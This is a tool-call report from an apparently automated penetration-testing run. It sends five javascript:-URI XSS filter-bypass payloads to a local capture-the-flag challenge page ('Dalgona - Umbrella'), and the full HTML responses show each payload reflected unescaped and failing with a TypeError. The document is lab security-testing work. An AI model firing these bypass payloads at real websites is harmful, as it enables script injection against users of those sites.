# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: xss_pure_read_bypass_test
- **Call ID**: 3ETR0zCIYjRhJOdb4MGC4XOaMbi

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32830
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=javascript:alert`XSS`
    /page?name=javascript:alert.call(null,'XSS')
    /page?name=javascript:(alert)('XSS')
    /page?name=javascript:void(0);alert('XSS')
    /page?name=javascript:window.alert('XSS')
redirect-times: 0
regexp-match: (?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=javascript:window.alert('XSS') -> Status: 200, Size: 1024 bytes
[info] [3/5] /page?name=javascript:(alert)('XSS') -> Status: 200, Size: 1019 bytes
[info] [4/5] /page?name=javascript:void(0);alert('XSS') -> Status: 200, Size: 1025 bytes
[info] [2/5] /page?name=javascript:alert.call(null,'XSS') -> Status: 200, Size: 1027 bytes
[info] [1/5] /page?name=javascript:alert`XSS` -> Status: 200, Size: 1015 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #5: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)' in response
[info] Request #3: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1934164919.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=javascript:window.alert('XSS')
Status: 200
Size: 1024 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:05:55 GMT
Content-Length: 1024


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > javascript:window.alert('XSS')>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  24 |                     <input type=text name=name placeholder="Enter your name..." > javascript:window.alert('XSS')>
  25 |                 </form>
  26 |             </div>


--- Request #3 ---
Path: /page?name=javascript:(alert)('XSS')
Status: 200
Size: 1019 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:05:55 GMT
Content-Length: 1019


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > javascript:(alert)('XSS')>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  24 |                     <input type=text name=name placeholder="Enter your name..." > javascript:(alert)('XSS')>
  25 |                 </form>
  26 |             </div>


--- Request #4 ---
Path: /page?name=javascript:void(0);alert('XSS')
Status: 200
Size: 1025 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:05:55 GMT
Content-Length: 1025


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > javascript:void(0);alert('XSS')>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  24 |                     <input type=text name=name placeholder="Enter your name..." > javascript:void(0);alert('XSS')>
  25 |                 </form>
  26 |             </div>


--- Request #2 ---
Path: /page?name=javascript:alert.call(null,'XSS')
Status: 200
Size: 1027 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:05:55 GMT
Content-Length: 1027


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > javascript:alert.call(null,'XSS')>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  24 |                     <input type=text name=name placeholder="Enter your name..." > javascript:alert.call(null,'XSS')>
  25 |                 </form>
  26 |             </div>


--- Request #1 ---
Path: /page?name=javascript:alert`XSS`
Status: 200
Size: 1015 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:05:57 GMT
Content-Length: 1015


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > javascript:alert`XSS`>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|TypeError|ReferenceError)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  24 |                     <input type=text name=name placeholder="Enter your name..." > javascript:alert`XSS`>
  25 |                 </form>
  26 |             </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=javascript:window.alert('XSS')          200      1024      
[info] 3      /page?name=javascript:(alert)('XSS')               200      1019      
[info] 4      /page?name=javascript:void(0);alert('XSS')         200      1025      
[info] 2      /page?name=javascript:alert.call(null,'XSS')       200      1027      
[info] 1      /page?name=javascript:alert`XSS`                   200      1015      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
